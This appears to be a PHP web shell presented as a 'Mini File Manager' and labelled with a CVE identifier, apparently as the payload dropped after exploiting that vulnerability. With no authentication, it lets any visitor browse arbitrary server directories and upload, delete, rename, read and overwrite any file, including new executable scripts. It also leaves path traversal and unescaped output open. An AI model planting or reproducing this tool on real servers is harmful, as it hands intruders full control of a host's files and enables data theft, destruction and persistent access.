CVE202682187_OK
<?php
$dir = $_GET['dir'] ?? __DIR__;
$dir = is_dir($dir) ? $dir : __DIR__;

// handle dir dari POST
if (isset($_POST['dir'])) {
  $dir = $_POST['dir'];
}

// upload
if (isset($_POST['upload'])) {
  move_uploaded_file($_FILES['f']['tmp_name'], $dir.'/'.$_FILES['f']['name']);
}

// delete
if (isset($_GET['delete'])) {
  $p = $dir.'/'.$_GET['delete'];
  is_dir($p) ? rmdir($p) : unlink($p);
}

// rename
if (isset($_POST['rename'])) {
  rename($dir.'/'.$_POST['old'], $dir.'/'.$_POST['new']);
}

// save edit
if (isset($_POST['save'])) {
  file_put_contents($dir.'/'.$_POST['file'], $_POST['content']);
}

// create folder
if (isset($_POST['mkdir'])) {
  $folder = preg_replace('/[^a-zA-Z0-9_-]/','', $_POST['folder']);
  if ($folder) {
    mkdir($dir.'/'.$folder);
  }
}

// breadcrumb
function breadcrumb($dir) {
  $parts = explode(DIRECTORY_SEPARATOR, $dir);
  $path = '';
  $out = [];

  if (DIRECTORY_SEPARATOR === '\\') {
    $path = array_shift($parts);
    $out[] = "<a href='?dir=" . urlencode($path) . "'>$path</a>";
  } else {
    $out[] = "<a href='?dir=/'>/</a>";
  }

  foreach ($parts as $p) {
    if ($p === '') continue;
    $path .= DIRECTORY_SEPARATOR . $p;
    $out[] = "<a href='?dir=" . urlencode($path) . "'>$p</a>";
  }

  return implode(" › ", $out);
}

$files = scandir($dir);
?>

<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Mini File Manager</title>

<style>
body {font-family:Arial;background:#0f172a;color:#e2e8f0;padding:20px;}
a {color:#22c55e;text-decoration:none;}
a:hover {text-decoration:underline;}
.box {background:#1e293b;padding:10px;border-radius:8px;margin-bottom:15px;}
.file {padding:6px;border-bottom:1px solid #334155;display:flex;justify-content:space-between;}
.file:hover {background:#334155;}
input,button,textarea {background:#020617;color:#fff;border:1px solid #334155;padding:5px;border-radius:5px;}
textarea {width:100%;height:300px;}
</style>

</head>
<body>

<h3>📁 <?= breadcrumb($dir) ?></h3>

<div class="box">
  <form>
    <input name="dir" value="<?= htmlspecialchars($dir) ?>" style="width:300px">
    <button>Go</button>
  </form>
  <br>
  <a href="?dir=<?= urlencode(dirname($dir)) ?>">⬆️ Up</a>
</div>

<!-- upload -->
<div class="box">
  <form method="post" enctype="multipart/form-data">
    <input type="hidden" name="dir" value="<?= htmlspecialchars($dir) ?>">
    <input type="file" name="f">
    <button name="upload">Upload</button>
  </form>
</div>

<!-- create folder -->
<div class="box">
  <form method="post">
    <input type="hidden" name="dir" value="<?= htmlspecialchars($dir) ?>">
    <input name="folder" placeholder="new folder">
    <button name="mkdir">Create Folder</button>
  </form>
</div>

<!-- list -->
<div class="box">
<?php foreach ($files as $f): if ($f=='.'||$f=='..') continue; ?>
  <?php $path = $dir.'/'.$f; ?>
  
  <div class="file">
    <div>
      <?php if (is_dir($path)): ?>
        📁 <a href="?dir=<?= urlencode($path) ?>"><?= $f ?></a>
      <?php else: ?>
        📄 <?= $f ?>
        <a href="?edit=<?= urlencode($f) ?>&dir=<?= urlencode($dir) ?>">edit</a>
      <?php endif; ?>
    </div>

    <div>
      <a href="?delete=<?= urlencode($f) ?>&dir=<?= urlencode($dir) ?>">❌</a>

      <form method="post" style="display:inline">
        <input type="hidden" name="old" value="<?= $f ?>">
        <input type="hidden" name="dir" value="<?= htmlspecialchars($dir) ?>">
        <input name="new" placeholder="rename" style="width:80px">
        <button name="rename">OK</button>
      </form>
    </div>
  </div>
<?php endforeach; ?>
</div>

<!-- editor -->
<?php if (isset($_GET['edit'])): 
  $file = $_GET['edit'];
  $content = @file_get_contents($dir.'/'.$file);
?>
<div class="box">
  <form method="post">
    <input type="hidden" name="file" value="<?= $file ?>">
    <input type="hidden" name="dir" value="<?= htmlspecialchars($dir) ?>">
    <b>Edit: <?= $file ?></b>
    <textarea name="content"><?= htmlspecialchars($content) ?></textarea>
    <br>
    <button name="save">Save</button>
  </form>
</div>
<?php endif; ?>

</body>
</html>